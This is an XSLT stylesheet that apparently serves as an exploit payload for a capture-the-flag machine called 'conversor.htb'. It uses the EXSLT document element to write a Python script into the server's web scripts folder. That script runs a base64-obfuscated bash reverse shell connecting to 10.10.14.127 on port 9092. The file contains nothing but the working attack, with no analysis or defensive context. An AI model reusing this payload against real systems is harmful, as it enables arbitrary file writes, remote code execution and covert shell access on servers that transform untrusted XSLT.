<?xml version="1.0" encoding="UTF-8"?>
<xsl:stylesheet
        xmlns:xsl="http://www.w3.org/1999/XSL/Transform"
    xmlns:ptswarm="http://exslt.org/common"
    extension-element-prefixes="ptswarm"
    version="1.0">
<xsl:template match="/">
  <ptswarm:document href="/var/www/conversor.htb/scripts/test2.py" method="text">
import os

os.system(
      "printf KGJhc2ggPiYgL2Rldi90Y3AvMTAuMTAuMTQuMTI3LzkwOTIgMD4mMSkgJg==|base64 -d|bash"
)
  </ptswarm:document>
</xsl:template>
</xsl:stylesheet>
